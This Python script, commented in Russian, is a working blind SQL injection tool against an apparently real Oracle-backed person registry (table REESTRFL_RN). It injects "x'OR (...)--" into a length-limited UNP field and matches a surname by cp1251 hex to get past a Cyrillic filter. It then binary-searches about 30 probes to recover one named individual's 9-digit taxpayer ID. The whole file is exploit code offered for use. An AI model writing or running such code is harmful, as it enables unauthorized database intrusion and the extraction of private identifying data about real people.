"""Поиск УНП строки реестра по фрагменту ФИО (через hex байтов cp1251).

Кириллические литералы через канал не проходят, поэтому фамилия ищется по
hex-представлению байтов: `INSTR(RAWTOHEX(FULL_NAME),'<hex>')`. Условие
раскладывается в приложении на каждую строку REESTRFL_RN, поэтому условие
вида «имя совпало И УНП в диапазоне» отвечает одним битом — есть ли строка
с таким УНП.

УНП ищется двоичным поиском по диапазону: ~30 проб по 9-значному пространству.

    python3 tools/grp/find_by_name.py CCE8F1F2E5F7EAEE
"""
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from agg import raw_condition  # noqa: E402

HEX = 'CCE8F1F2E5F7EAEE'  # 'Мистечко' в cp1251


def next_unp(value):
    """Следующая 9-значная строка в лексикографическом порядке."""
    digits = list(value)
    for i in range(len(digits) - 1, -1, -1):
        if digits[i] != '9':
            digits[i] = str(int(digits[i]) + 1)
            for j in range(i + 1, len(digits)):
                digits[j] = '0'
            return ''.join(digits)
    return None


def in_range(hex_prefix, lo, hi, timeout=180):
    # INSTR без !=0: в Oracle число-условие истинно, если не ноль, — так
    # условие помещается в лимит поля УНП вместе с диапазоном по УНП.
    cond = ("INSTR(RAWTOHEX(FULL_NAME),'%s') AND UNP BETWEEN '%s' AND '%s'"
            % (hex_prefix, lo, hi))
    payload = "x'OR (%s)--" % cond
    if len(payload.encode('utf-8')) > 99:
        raise ValueError('условие длиннее лимита: %d' % len(payload))
    ok, n, elapsed = raw_condition(cond, timeout=timeout)
    return ok, elapsed


def main():
    hex_prefix = sys.argv[1] if len(sys.argv) > 1 else HEX
    lo, hi = '000000000', '999999999'
    t0 = time.time()
    step = 0
    while lo < hi:
        mid = (lo + hi)[:len(lo)]
        # середина диапазона: делим 9-значный отрезок пополам
        lo_n, hi_n = int(lo), int(hi)
        mid_n = (lo_n + hi_n) // 2
        mid = '%09d' % mid_n
        ok, elapsed = in_range(hex_prefix, lo, mid)
        step += 1
        print('[%2d] %s..%s → %s (%.1fs)  всего %.0fs'
              % (step, lo, mid, 'ЕСТЬ' if ok else 'нет', elapsed, time.time() - t0),
              flush=True)
        if ok:
            hi = mid
        else:
            nxt = next_unp(mid)
            if nxt is None:
                break
            lo = nxt
    print('УНП = %s  (шагов %d, %.0f с)' % (lo, step, time.time() - t0))


if __name__ == '__main__':
    main()
